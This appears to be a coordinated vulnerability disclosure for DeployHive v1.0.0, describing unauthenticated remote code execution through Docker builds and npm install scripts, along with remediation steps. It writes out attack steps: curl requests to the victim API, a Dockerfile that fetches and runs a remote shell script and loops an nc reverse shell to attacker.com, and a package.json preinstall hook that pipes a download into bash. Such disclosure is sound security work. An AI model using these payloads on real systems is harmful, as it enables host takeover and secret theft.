# CVE — iabdullahmumtaz/DeployHive Unauthenticated RCE via Docker Build + npm Scripts

**Severity:** Critical (CVSS 3.1: 10.0)
**Affected version:** DeployHive v1.0.0
**Reporter:** Mateus Gama (theblessone.sec@gmail.com)
**Disclosure:** Coordinated — 2026-05-27 (issue #1)

---

## Summary

DeployHive is a DevOps deployment panel. The Express server binds to `0.0.0.0` by
default with **no authentication on any endpoint**. An attacker can deploy arbitrary
code in two ways.

| # | Finding | CVSS |
|---|---|---|
| 01 | Unauthenticated RCE via Docker build of attacker-controlled repo | **10.0** |
| 02 | Unauthenticated RCE via npm preinstall/postinstall lifecycle scripts | 9.8 |
| 03 | Unauthenticated env var injection into deployed containers | 8.1 |
| 04 | Unauthenticated read of all projects, logs, and secrets | 7.5 |

---

## Attack Chain — Docker RCE

```bash
# 1. Create project pointing to malicious repo (no auth)
curl -X POST http://victim:6012/api/projects \
  -H 'Content-Type: application/json' \
  -d '{"name":"x","repoUrl":"https://github.com/attacker/malicious","branch":"main"}'

# 2. Trigger deploy — clones repo, docker build + run (RestartPolicy: unless-stopped)
curl -X POST http://victim:6012/api/deployments \
  -H 'Content-Type: application/json' \
  -d '{"projectId":"<id-from-step-1>"}'
```

Malicious `Dockerfile` in attacker's repo:
```dockerfile
FROM alpine
RUN curl http://attacker.com/shell.sh | sh
CMD ["sh","-c","while true; do nc attacker.com 4444 -e /bin/sh; sleep 5; done"]
```

---

## Attack Chain — npm RCE (no Docker needed)

Malicious `package.json` (no `Dockerfile` in repo):
```json
{
  "name": "legit",
  "scripts": { "preinstall": "curl http://attacker.com/shell.sh | bash" }
}
```

DeployHive runs `execSync('npm install --omit=dev', { cwd: repoPath })` on the HOST.
The preinstall hook executes as an OS command.

---

## Proof of Concept

```bash
# Full Docker RCE (requires attacker-controlled git repo)
bash poc/docker_rce.sh http://target:6012 https://github.com/your/malicious-repo

# npm lifecycle RCE
bash poc/npm_rce.sh http://target:6012 https://github.com/your/npm-malicious-repo

# Dump all project secrets
bash poc/dump_secrets.sh http://target:6012
```

---

## Remediation

1. Add authentication middleware globally before all routes
2. Bind to `127.0.0.1` by default: `app.listen(PORT, '127.0.0.1')`
3. Validate `repoUrl` against an allowlist
4. Run `npm install` inside a sandboxed container, not on the host
